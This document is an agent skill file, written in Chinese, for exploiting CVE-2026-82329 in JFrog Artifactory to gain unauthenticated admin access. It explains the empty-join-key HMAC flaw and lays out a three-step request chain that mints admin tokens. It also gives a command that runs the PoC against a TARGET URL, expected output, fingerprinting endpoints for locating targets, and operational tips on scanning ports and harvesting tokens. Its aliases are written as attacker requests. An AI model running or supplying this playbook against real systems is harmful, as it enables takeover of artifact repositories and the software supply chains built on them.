---
name: jfrog-artifactory-authbypass-2026
aliases: ["那个制品库没登录就能拿管理员", "免登录进artifactory后台", "maven私服能直接进吗", "制品库admin怎么拿"]
description: Use when 目标跑 JFrog Artifactory（未认证拿 admin）。 口语：那个制品库没登录就能拿管理员
version: 1.0.0
tags: [jfrog, artifactory, jfrog-access, cve-2026-82329, 82329, unauth, auth-bypass, admin-token, join-key, blank-join-key, hmac, jwt, cluster-join, registry-join, 8082, 9-8, cwe-287, in-the-wild, 7-161-19, 7-161-20, token-forge]
---

# JFrog Artifactory 未认证 → 平台 admin（CVE-2026-82329）

```
CVSS 9.8 (AV:N/AC:L/PR:N/UI:N/C:H/I:H/A:H) · CWE-287 · 2026-08-28 披露 · 在野利用
复现基线：artifactory-oss 7.161.19（漏洞，Access 7.191.11）
          7.161.20（修复，Access 7.191.14）
```

## 根因（从厂商补丁字节码差分反推）

Access 服务用平台 **join key** 当 HMAC secret 验集群 join JWT。
漏洞版本里这段：

```java
// VULNERABLE (7.191.11)
Arrays.stream(joinKey.get().split(",")).map(String::trim).forEach(jKey -> {
    JoinKeyHashPair hashPair = new JoinKeyHashPair(jKey);      // jKey == "" 被允许
    joinKeyListValuesForContext.put(hashPair.getHash(), hashPair);
});
```

**空字符串进了 trusted set。** 于是你可以用空 join key 自己签一个 join JWT，
Access 会认。修复版加了 blank 检查。

## 三步拿 admin（全程未认证）

```
1. POST /registry/join          → 201  mint SERVICE token (scp=admin)
2. GET  /access/api/v1/tokens   → 200  ADMIN token (scp=applied-permissions/admin, aud=*)
3. 证明：GET /artifactory/api/system/configuration → 200（该端点未认证是 401）
```

## 执行

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/dinosn__cve-2026-82329-jfrog-artifactory
python3 poc/cve_2026_82329_poc.py http://TARGET:8082

# 本地复现（Docker lab，含漏洞/修复双版本 A/B）
bash lab/run-lab.sh
```

输出应该长这样：
```
[+] Step 1  /registry/join           -> HTTP 201  SERVICE token minted (scp=admin)
[+] Step 2  /access/api/v1/tokens    -> HTTP 200  ADMIN token
[+] Step 3  GET /artifactory/api/system/configuration -> HTTP 200 (admin-only)
```

## 判据

```
L1  POST /registry/join 返回 201     → 空 join key 被接受
L2  /access/api/v1/tokens 返回 200   → admin token 到手
L3  /artifactory/api/system/configuration 返回 200（不是 401）→ admin 能力确认
```

## 指纹

```
8082  → Artifactory 主端口（也有 8081）
/artifactory/api/system/ping  → 200 即 Artifactory
X-Artifactory-Id 响应头
/access/api/v1/  → Access 服务
```

## 坑

- **默认自建才有空 join key**。集群化过的实例 join key 已设置 → 打不动。
- 端口不一定是 8082，老版本用 8081，先扫。
- 拿到 admin token 后别急着删人，先 `GET /access/api/v1/tokens` 列全部 token（这就是证据）。
- POC 是 URL 参数化的，`http://TARGET:8082` 不带尾斜杠。

## 关联

`infra-app-rce-pack-2026`、`admin-token-acquisition`、`ci-cd-pipeline-pentest`。
